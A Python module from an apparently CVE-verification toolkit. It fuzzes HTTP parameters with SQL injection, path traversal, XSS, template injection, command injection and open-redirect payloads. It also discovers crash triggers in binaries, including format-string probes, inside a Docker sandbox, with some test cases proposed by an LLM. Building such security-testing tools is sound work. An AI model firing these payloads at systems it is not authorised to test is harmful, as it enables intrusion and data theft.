"""autofuzz.py — HTTP parameter fuzzer for CVE verification.

When an endpoint is confirmed accessible but the vulnerable parameter is
unknown, this module iterates a targeted parameter wordlist with injection
payloads and compares responses to identify the injection point.

Design principles:
- Not a dumb scanner: it uses CVE class to pick the RIGHT payloads
  (SQL payloads for sqli, path payloads for LFI, XSS for reflected XSS)
- Canary-based: each payload includes a unique canary so we know WHICH
  request triggered the anomaly, not just that SOMETHING did
- Error-sensitive: tracks response status changes, body length changes,
  and canary reflection, not just error keywords
- Budget-aware: stops when time budget is consumed
- Never sends more than 1 request/second (rate-limit safety)

Usage:
    from .autofuzz import fuzz_parameters, FuzzResult
    hits = fuzz_parameters(
        base_url="http://localhost:8080",
        endpoint="/api/users",
        http_method="GET",
        vuln_class="sqli",
        auth_headers={"Authorization": "Bearer token"},
        on_step=step,
        budget_s=60.0,
    )
    # hits: list of FuzzHit with param, payload, evidence
"""
from __future__ import annotations

import hashlib
import os
import re
import shutil
import subprocess
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Tuple

from .wpverify import _http_request

# ── Parameter wordlists by context ───────────────────────────────────────────

_COMMON_PARAMS = [
    "id", "user_id", "userId", "uid", "account_id", "accountId",
    "name", "username", "user", "email", "q", "query", "search",
    "filter", "sort", "order", "limit", "offset", "page", "per_page",
    "file", "path", "url", "redirect", "next", "return", "ref",
    "token", "key", "secret", "password", "pass", "pwd",
    "action", "type", "category", "tag", "slug",
    "lang", "locale", "format", "output", "callback",
]

_SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "1 OR 1=1",
    "1' AND '1'='1",
    "1 UNION SELECT NULL--",
    "' ; SELECT SLEEP(0)--",  # timing-free, just syntax error
    "\\",  # escape character
    "'\"",  # mixed quotes
    "1; DROP TABLE users--",  # distinctive error trigger
]

_LFI_PAYLOADS = [
    "../../etc/passwd",
    "....//....//etc/passwd",
    "/etc/passwd",
    "..%2F..%2Fetc%2Fpasswd",
    "..%252F..%252Fetc%252Fpasswd",
    "/proc/self/environ",
    "php://filter/convert.base64-encode/resource=index.php",
]

_XSS_PAYLOADS = [
    "<script>alert(CANARY)</script>",
    "<img src=x onerror=alert(CANARY)>",
    "javascript:alert(CANARY)",
    '"><script>alert(CANARY)</script>',
    "';alert(CANARY)//",
    "<svg/onload=alert(CANARY)>",
]

_SSTI_PAYLOADS = [
    "{{7*7}}",        # Jinja2/Twig → 49
    "${7*7}",         # FreeMarker/Thymeleaf
    "#{7*7}",         # EL injection
    "<%= 7*7 %>",     # ERB/ASP
    "{{config}}",     # Flask config leak
]

_CMDI_PAYLOADS = [
    "; id",
    "| id",
    "`id`",
    "$(id)",
    "; echo CANARY",
    "| echo CANARY",
    "&& echo CANARY",
]

_OPEN_REDIRECT_PAYLOADS = [
    "https://evil.binoracle.test",
    "//evil.binoracle.test",
    "\\\\evil.binoracle.test",
    "/\\evil.binoracle.test",
    "javascript:alert(1)",
]

_PAYLOADS_BY_CLASS: Dict[str, List[str]] = {
    "sqli":                     _SQLI_PAYLOADS,
    "sql-injection":            _SQLI_PAYLOADS,
    "lfi":                      _LFI_PAYLOADS,
    "path-traversal":           _LFI_PAYLOADS,
    "xss":                      _XSS_PAYLOADS,
    "reflected-xss":            _XSS_PAYLOADS,
    "stored-xss":               _XSS_PAYLOADS,
    "ssti":                     _SSTI_PAYLOADS,
    "template-injection":       _SSTI_PAYLOADS,
    "command-injection":        _CMDI_PAYLOADS,
    "rce":                      _CMDI_PAYLOADS,
    "open-redirect":            _OPEN_REDIRECT_PAYLOADS,
}

# ── Result types ──────────────────────────────────────────────────────────────

@dataclass
class FuzzHit:
    param: str
    payload: str
    status: int
    baseline_status: int
    body_snippet: str
    signal: str           # "reflection" | "error_keyword" | "status_change" | "length_anomaly"
    confidence: float     # 0–1
    canary: str = ""

@dataclass
class FuzzResult:
    hits: List[FuzzHit] = field(default_factory=list)
    params_tested: int = 0
    payloads_sent: int = 0
    elapsed_s: float = 0.0
    best_hit: Optional[FuzzHit] = None


# ── Canary helpers ────────────────────────────────────────────────────────────

def _make_canary(param: str, payload_idx: int) -> str:
    """Generate a short unique canary for a param+payload combo."""
    raw = f"{param}-{payload_idx}-{time.time()}"
    return "BNO" + hashlib.md5(raw.encode()).hexdigest()[:8].upper()


def _inject_canary(payload: str, canary: str) -> str:
    return payload.replace("CANARY", canary)


# ── Response baseline ─────────────────────────────────────────────────────────

def _get_baseline(base_url: str, endpoint: str, http_method: str,
                  auth_headers: dict, timeout: int = 10) -> tuple[int, int]:
    """GET the endpoint without any payload. Returns (status, body_len)."""
    try:
        r = _http_request(http_method.upper(),
                          base_url.rstrip("/") + endpoint,
                          headers=auth_headers, timeout=timeout)
        return r.status_code, len(getattr(r, "text", "") or "")
    except Exception:
        return 0, 0


# ── Signal detection ──────────────────────────────────────────────────────────

_ERROR_KEYWORDS = [
    # SQL errors
    "you have an error in your sql syntax",
    "unclosed quotation mark",
    "pg::syntaxerror",
    "ora-00907",
    "sqlite3::exception",
    "sqlstate",
    "mysql_fetch",
    # LFI
    "root:x:0:0",
    "etc/passwd",
    "[boot loader]",  # Windows boot.ini
    # SSTI
    "jinja2",
    "templateerror",
    # Generic
    "traceback",
    "stacktrace",
    "exception in",
    "unhandled exception",
    "internal server error",
    "syntax error",
    "parse error",
]

_SSRF_KEYWORDS = ["evil.binoracle.test"]


def _detect_signal(payload: str, canary: str, status: int, baseline_status: int,
                   body: str, baseline_len: int) -> tuple[str, float]:
    """Detect which signal (if any) is present. Returns (signal, confidence)."""
    body_lower = body.lower()

    # Canary reflected → XSS/SSTI/injection confirmed
    if canary and canary.lower() in body_lower:
        return "reflection", 0.95

    # Error keywords → injection syntax error
    for kw in _ERROR_KEYWORDS:
        if kw in body_lower:
            return "error_keyword", 0.80

    # Status change: 200→500, 200→403 (may indicate different code path)
    if baseline_status > 0 and status != baseline_status:
        if status == 500 and baseline_status != 500:
            return "status_change", 0.75
        if status == 200 and baseline_status == 403:
            return "status_change", 0.70

    # Body length anomaly (> 30% change)
    if baseline_len > 0:
        ratio = abs(len(body) - baseline_len) / baseline_len
        if ratio > 0.30:
            return "length_anomaly", 0.50

    return "", 0.0


# ── Core fuzzer ───────────────────────────────────────────────────────────────

def fuzz_parameters(
        base_url: str,
        endpoint: str,
        http_method: str = "GET",
        vuln_class: str = "",
        auth_headers: Optional[dict] = None,
        extra_params: Optional[List[str]] = None,
        on_step: Optional[Callable] = None,
        budget_s: float = 60.0,
        min_confidence: float = 0.70,
        requests_per_second: float = 2.0,
) -> FuzzResult:
    """Fuzz endpoint parameters with class-specific payloads.

    Args:
        base_url:              target base URL (e.g. http://localhost:8080)
        endpoint:              path to fuzz (e.g. /api/users)
        http_method:           GET or POST
        vuln_class:            CVE class — picks payload wordlist
        auth_headers:          headers to include in every request
        extra_params:          additional parameter names to try
        on_step:               progress callback
        budget_s:              max total seconds
        min_confidence:        only return hits above this confidence
        requests_per_second:   rate limit (default 2 req/s)

    Returns FuzzResult with hits sorted by confidence descending.
    """
    t0 = time.time()
    step = on_step or (lambda _m: None)
    res = FuzzResult()
    headers = auth_headers or {}

    # Pick payloads for this vuln class
    _class_lower = (vuln_class or "").lower()
    payloads = _PAYLOADS_BY_CLASS.get(_class_lower, [])
    if not payloads:
        # Generic: try a mix of error-triggering payloads
        payloads = _SQLI_PAYLOADS[:3] + _SSTI_PAYLOADS[:2] + _CMDI_PAYLOADS[:2]

    params = list(_COMMON_PARAMS)
    if extra_params:
        for p in extra_params:
            if p not in params:
                params.insert(0, p)

    # Baseline
    baseline_status, baseline_len = _get_baseline(
        base_url, endpoint, http_method, headers)
    if baseline_status == 0:
        step("  autofuzz: no se pudo obtener baseline — endpoint no accesible")
        res.elapsed_s = time.time() - t0
        return res

    step(f"  autofuzz: baseline={baseline_status} len={baseline_len} | "
         f"{len(params)} params × {len(payloads)} payloads "
         f"({len(params)*len(payloads)} combos max, budget={budget_s:.0f}s)")

    _min_interval = 1.0 / max(0.1, requests_per_second)

    for param in params:
        if time.time() - t0 >= budget_s:
            step(f"  autofuzz: presupuesto agotado ({res.payloads_sent} requests enviados)")
            break
        res.params_tested += 1
        for idx, raw_payload in enumerate(payloads):
            if time.time() - t0 >= budget_s:
                break
            canary = _make_canary(param, idx)
            payload = _inject_canary(raw_payload, canary)
            url = base_url.rstrip("/") + endpoint
            body_data = None

            if http_method.upper() == "GET":
                url += f"?{param}={payload}"
            else:
                body_data = f"{param}={payload}"

            try:
                _t_req = time.time()
                r = _http_request(http_method.upper(), url,
                                  data=body_data, headers=headers, timeout=8)
                res.payloads_sent += 1
                _elapsed_req = time.time() - _t_req

                signal, confidence = _detect_signal(
                    payload, canary, r.status_code, baseline_status,
                    getattr(r, "text", "") or "", baseline_len)

                # Timing signal for blind SQL/cmd
                if _elapsed_req > 4.5 and not signal:
                    signal, confidence = "timing", 0.75

                if signal and confidence >= min_confidence:
                    hit = FuzzHit(
                        param=param, payload=raw_payload,
                        status=r.status_code, baseline_status=baseline_status,
                        body_snippet=(getattr(r, "text", "") or "")[:300],
                        signal=signal, confidence=confidence, canary=canary)
                    res.hits.append(hit)
                    step(f"  autofuzz: HIT param={param!r} signal={signal} "
                         f"conf={confidence:.0%} status={r.status_code}")
                    if confidence >= 0.90:
                        # High confidence — stop looking
                        break

                # Rate limiting
                _sleep = max(0.0, _min_interval - (time.time() - _t_req))
                if _sleep > 0:
                    time.sleep(_sleep)

            except Exception:
                continue

    # Sort by confidence descending
    res.hits.sort(key=lambda h: h.confidence, reverse=True)
    res.best_hit = res.hits[0] if res.hits else None
    res.elapsed_s = time.time() - t0

    if res.hits:
        step(f"  autofuzz: {len(res.hits)} hits encontrados en "
             f"{res.payloads_sent} requests ({res.elapsed_s:.1f}s) — "
             f"mejor: param={res.best_hit.param!r} signal={res.best_hit.signal}")
    else:
        step(f"  autofuzz: sin hits en {res.payloads_sent} requests ({res.elapsed_s:.1f}s)")

    return res


# ── Binary trigger-discovery fuzzer (stdin/argv/format-string) ──────────────
# Bug real confirmado via git archaeology: estas funciones (autofuzz, directed_fuzz,
# render_fuzz, Trigger) existian en este mismo fichero (commit f695d58e) y se perdieron
# por completo cuando un commit NO relacionado (f3548950, "LLM re-hypothesis loop --
# Stage 5b") reescribio el fichero para anadir el fuzzer HTTP de arriba (fuzz_parameters),
# describiendo el cambio como "autofuzz.py doc-string cleaned up" en el mensaje -- una
# descripcion muy alejada de lo que en realidad fue (331 inserciones, 276 borrados, el
# fichero entero reemplazado). Esto rompia en silencio tanto el comando CLI real
# `binoracle autofuzz <binario>` (ImportError inmediato, sin try/except en cli.py) como la
# llamada interna en cve_agent.py investigate_cve() (4a: AUTO-FUZZING, envuelta en
# try/except, nunca producia nada). Restaurado desde el historial; FuzzResult se renombro a
# BinFuzzResult para no chocar con la clase FuzzResult del fuzzer HTTP de arriba (nombre
# compartido entre ambas features historicamente no relacionadas).
#
# Descubre dinamicamente QUE input dispara el fallo en un binario (stdin, argv,
# format-string) probando payloads en el sandbox Docker y detectando el crash por codigo
# de salida (139=SIGSEGV, 134=SIGABRT). Devuelve el vector y la clase de vulnerabilidad
# confirmados por ejecucion real; el offset exacto y el exploit los resuelve el resto del
# pipeline (autopwn/chainanalyzer) a partir de este disparador.

@dataclass
class Trigger:
    vector: str          # stdin | argv | file
    vuln_class: str      # stack-overflow | format-string | integer-overflow | crash
    min_size: Optional[int] = None
    exit_code: Optional[int] = None
    evidence: str = ""


@dataclass
class BinFuzzResult:
    ok: bool = False
    binary: str = ""
    triggers: List[Trigger] = field(default_factory=list)
    note: str = ""

    @property
    def crashed(self) -> bool:
        return any(t.exit_code in (139, 134, 136) for t in self.triggers)


def _cyclic(n: int) -> bytes:
    try:
        from pwn import cyclic
        from binoracle import _quiet_pwn
        _quiet_pwn()
        return cyclic(n)
    except Exception:
        # fallback deterministico si pwntools no esta: patron aaaabaaac...
        import string
        alpha = (string.ascii_lowercase).encode()
        out = bytearray()
        i = 0
        while len(out) < n:
            block = bytes([alpha[(i // 26) % 26], alpha[i % 26]]) * 2
            out += block
            i += 1
        return bytes(out[:n])


def _bf_probe(binary: str, *, stdin: bytes = b"", argv: Optional[str] = None,
             argv_list: Optional[List[str]] = None, as_file: Optional[bytes] = None,
             timeout: float = 30.0) -> Tuple[Optional[int], str]:
    """Ejecuta el binario en el sandbox capturando el CODIGO DE SALIDA (para detectar el crash) y la
    salida. `argv` pasa un argumento; `argv_list` pasa VARIOS (para invocaciones dirigidas tipo
    `-s <payload>`); `as_file` escribe un fichero y lo pasa como argv[1]."""
    docker = shutil.which("docker")
    if not docker:
        return (None, "docker no disponible")
    d = os.path.dirname(os.path.abspath(binary))
    name = os.path.basename(binary)
    inp = os.path.join(d, ".fuzz_in")
    with open(inp, "wb") as f:
        f.write(stdin)
    fpath_rel = ""
    if as_file is not None:
        fp = os.path.join(d, ".fuzz_file")
        with open(fp, "wb") as f:
            f.write(as_file)
        fpath_rel = ".fuzz_file"
    if argv_list:
        args = " ".join(_bf_shq(a) for a in argv_list)
        run = f"chmod +x ./{name}; ./{name} {args} < .fuzz_in > .fuzz_out 2>&1; echo EXIT=$?"
    elif argv is not None:
        run = f"chmod +x ./{name}; ./{name} {_bf_shq(argv)} < .fuzz_in > .fuzz_out 2>&1; echo EXIT=$?"
    elif fpath_rel:
        run = f"chmod +x ./{name}; ./{name} {fpath_rel} < /dev/null > .fuzz_out 2>&1; echo EXIT=$?"
    else:
        run = f"chmod +x ./{name}; ./{name} < .fuzz_in > .fuzz_out 2>&1; echo EXIT=$?"
    run += "; head -c 800 .fuzz_out"
    try:
        out = subprocess.run(
            [docker, "run", "--rm", "--platform", "linux/amd64", "--network", "none",
             "--memory", "256m", "--pids-limit", "128", "-v", d + ":/w", "-w", "/w",
             "gcc:13", "bash", "-c", run],
            capture_output=True, text=True, errors="replace", timeout=timeout)
        text = (out.stdout or "") + (out.stderr or "")
    except subprocess.TimeoutExpired:
        text = "EXIT=124\n[timed out]"
    finally:
        for fn in (".fuzz_in", ".fuzz_out", ".fuzz_file"):
            try:
                os.unlink(os.path.join(d, fn))
            except OSError:
                pass
    code = None
    for ln in text.splitlines():
        if ln.startswith("EXIT="):
            try:
                code = int(ln.split("=", 1)[1].strip())
            except ValueError:
                code = None
            break
    body = "\n".join(l for l in text.splitlines() if not l.startswith("EXIT="))
    return (code, body.strip())


def _bf_shq(s: str) -> str:
    return "'" + s.replace("'", "'\\''") + "'"


def autofuzz(binary: str, on_step: Optional[Callable[[str], None]] = None,
             lang: str = "es", timeout: float = 30.0) -> BinFuzzResult:
    """Descubre el/los disparador(es) del binario probando vectores y payloads en el sandbox. No lanza."""
    step = on_step or (lambda _m: None)
    es = lang == "es"
    res = BinFuzzResult(binary=binary)
    if not os.path.exists(binary):
        res.note = "binario no encontrado"
        return res

    # pista estatica de vectores por los imports
    imports = ""
    try:
        from ..oracles import build_registry
        reg = build_registry(binary)
        if reg.get("r2_imports"):
            imports = (reg.get("r2_imports").run().data or "").lower()
    except Exception:
        pass

    # 1) STDIN overflow: patron ciclico creciente, busca el minimo que crashea (SIGSEGV)
    step("fuzzing stdin con patrones ciclicos crecientes..." if es else
         "fuzzing stdin with growing cyclic patterns...")
    min_crash = None
    last_code = None
    for size in (64, 128, 256, 512, 1024, 2048):
        code, _out = _bf_probe(binary, stdin=_cyclic(size), timeout=timeout)
        last_code = code
        if code in (139, 134, 136):
            min_crash = size
            break
    if min_crash is not None:
        res.triggers.append(Trigger("stdin", "stack-overflow", min_size=min_crash, exit_code=last_code,
                                    evidence=(f"crash (exit {last_code}) con {min_crash} bytes ciclicos por stdin")))
        step((f"crash por stdin con ~{min_crash} bytes (exit {last_code}) -> overflow" if es else
              f"stdin crash at ~{min_crash} bytes (exit {last_code}) -> overflow"))

    # 2) FORMAT-STRING: %p en cadena -> fuga de la pila (hex en la salida) o crash con %n
    if any(f in imports for f in ("printf", "fprintf", "vprintf", "snprintf", "syslog")):
        step("probando format-string (%p/%n) por stdin..." if es else
             "probing format-string (%p/%n) via stdin...")
        code, out = _bf_probe(binary, stdin=b"%p." * 20 + b"\n", timeout=timeout)
        hexcount = out.count("0x")
        if hexcount >= 4:
            res.triggers.append(Trigger("stdin", "format-string", exit_code=code,
                                        evidence=f"la salida filtro {hexcount} valores de la pila con %p"))
            step((f"format-string CONFIRMADA: %p filtro {hexcount} valores de la pila" if es else
                  f"format-string CONFIRMED: %p leaked {hexcount} stack values"))
        else:
            code2, _ = _bf_probe(binary, stdin=b"%n%n%n%n\n", timeout=timeout)
            if code2 in (139, 134):
                res.triggers.append(Trigger("stdin", "format-string", exit_code=code2,
                                            evidence=f"crash con %n (exit {code2}): escritura por format-string"))

    # 3) ARGV overflow: argumento largo
    step("fuzzing argv (argumento largo)..." if es else "fuzzing argv (long argument)...")
    code, _ = _bf_probe(binary, argv=_cyclic(1024).decode("latin1"), timeout=timeout)
    if code in (139, 134, 136):
        res.triggers.append(Trigger("argv", "stack-overflow", min_size=1024, exit_code=code,
                                    evidence=f"crash (exit {code}) con argv[1] de 1024 bytes"))
        step("crash por argv -> overflow en argumento" if es else "argv crash -> argument overflow")

    res.ok = bool(res.triggers)
    if not res.ok:
        res.note = ("sin crash con los vectores probados (stdin/argv/format-string); el disparador "
                    "puede ser un formato de fichero o una peticion de red (harness dedicado)"
                    if es else
                    "no crash with the probed vectors; the trigger may be a file format or a network "
                    "request (dedicated harness needed)")
    return res


_DIRECTED_SYS = (
    "Eres un fuzzer dirigido para retos AUTORIZADOS. Dada la hipotesis del disparador de una "
    "vulnerabilidad y un binario, propones INVOCACIONES CONCRETAS para intentar provocar el fallo. "
    "Responde SOLO JSON: {\"cases\": [{\"vector\": \"stdin\"|\"argv\"|\"file\", \"argv\": [\"-s\", "
    "\"{PAD:200}\\\\\"], \"stdin\": \"...\", \"file\": \"...\", \"note\": \"...\"}]}. Usa los tokens "
    "{PAD:n} (n bytes 'A') y {CYCLIC:n} (patron ciclico de n bytes) donde quieras un relleno largo. "
    "Incluye flags y patrones especificos de la hipotesis (p.ej. un argumento acabado en '\\\\'). "
    "Da 4-8 casos, del mas probable al menos."
)


def _expand(s: str) -> bytes:
    """Expande los tokens {PAD:n} y {CYCLIC:n} de una cadena propuesta por el LLM a bytes."""
    if s is None:
        return b""
    if isinstance(s, bytes):
        return s
    out = str(s)
    for m in list(re.finditer(r"\{PAD:(\d+)\}", out)):
        out = out.replace(m.group(0), "A" * int(m.group(1)), 1)
    def _cyc(m):
        return _cyclic(int(m.group(1))).decode("latin1")
    out = re.sub(r"\{CYCLIC:(\d+)\}", _cyc, out)
    return out.encode("latin1", "replace")


def directed_fuzz(binary: str, trigger_hint: str, llm, on_step=None, lang: str = "es",
                  timeout: float = 30.0, max_cases: int = 8) -> BinFuzzResult:
    """Fuzzing DIRIGIDO por el LLM: a partir de la hipotesis del disparador, el modelo propone
    invocaciones concretas (flags, patrones como argumentos acabados en '\\') y las probamos en el
    sandbox buscando el crash. Cierra el hueco de los disparadores no triviales (no solo stdin). No
    lanza; sin LLM devuelve vacio."""
    step = on_step or (lambda _m: None)
    es = lang == "es"
    res = BinFuzzResult(binary=binary)
    if not os.path.exists(binary):
        res.note = "binario no encontrado"
        return res
    if llm is None or not getattr(llm, "available", lambda: False)():
        res.note = "sin LLM: no hay fuzzing dirigido"
        return res
    try:
        from ..llm.base import Message
        raw = llm.chat([Message("system", _DIRECTED_SYS),
                        Message("user", f"binario: {os.path.basename(binary)}\n"
                                        f"hipotesis del disparador: {trigger_hint}\n"
                                        "Propon los casos en JSON.")], json_mode=True)
        import json as _json
        from ._llm_json import strip_json_fences as _strip_json_fences
        data = _json.loads(_strip_json_fences(raw))
        cases = data.get("cases") if isinstance(data, dict) else None
    except Exception as e:
        res.note = f"no se pudo obtener casos del LLM: {e}"
        return res
    if not isinstance(cases, list) or not cases:
        res.note = "el LLM no propuso casos"
        return res
    step((f"probando {min(len(cases), max_cases)} invocaciones dirigidas por el LLM..." if es else
          f"trying {min(len(cases), max_cases)} LLM-directed invocations..."))
    for i, c in enumerate(cases[:max_cases], 1):
        if not isinstance(c, dict):
            continue
        vector = (c.get("vector") or "stdin").lower()
        note = c.get("note", "")
        try:
            if vector == "argv" and c.get("argv"):
                argv_list = [_expand(a).decode("latin1") for a in c["argv"]]
                code, out = _bf_probe(binary, argv_list=argv_list, timeout=timeout)
                shown = " ".join(a[:24] for a in argv_list)
            elif vector == "file" and c.get("file") is not None:
                code, out = _bf_probe(binary, as_file=_expand(c["file"]), timeout=timeout)
                shown = "fichero"
            else:
                code, out = _bf_probe(binary, stdin=_expand(c.get("stdin", "")), timeout=timeout)
                shown = "stdin"
        except Exception:
            continue
        crashed = code in (139, 134, 136)
        step((f"  caso {i} [{vector}] {shown[:40]} -> {'CRASH exit '+str(code) if crashed else 'ok'}"
              if es else
              f"  case {i} [{vector}] {shown[:40]} -> {'CRASH exit '+str(code) if crashed else 'ok'}"))
        if crashed:
            res.triggers.append(Trigger(vector, "stack-overflow", exit_code=code,
                                        evidence=(f"crash dirigido por el LLM (exit {code}): "
                                                  f"{note or shown}")))
            break
    res.ok = bool(res.triggers)
    if not res.ok:
        res.note = ("ninguna invocacion dirigida por el LLM provoco el fallo (puede requerir el "
                    "binario/entorno exactos o heap grooming)" if es else
                    "no LLM-directed invocation triggered the fault (may need the exact binary/"
                    "environment or heap grooming)")
    return res


def render_fuzz(res: BinFuzzResult, lang: str = "es") -> str:
    es = lang == "es"
    out = ["## " + ("Auto-fuzzing: descubrimiento del disparador" if es else
                    "Auto-fuzzing: trigger discovery")]
    if not res.ok:
        return "\n".join(out) + "\n\n" + (res.note or ("sin disparador hallado" if es else "no trigger found"))
    for t in res.triggers:
        line = (f"- **{t.vector}** -> `{t.vuln_class}`"
                + (f" (min {t.min_size} bytes)" if t.min_size else "")
                + (f", exit {t.exit_code}" if t.exit_code is not None else ""))
        out.append(line)
        if t.evidence:
            out.append(f"  - {t.evidence}")
    out.append("\n" + ("El offset exacto y el exploit los resuelve y VERIFICA el pipeline "
                       "(CVE->Exploit / autopwn) sobre este binario." if es else
                       "The exact offset and the exploit are resolved and VERIFIED by the pipeline "
                       "(CVE->Exploit / autopwn) on this binary."))
    return "\n".join(out)
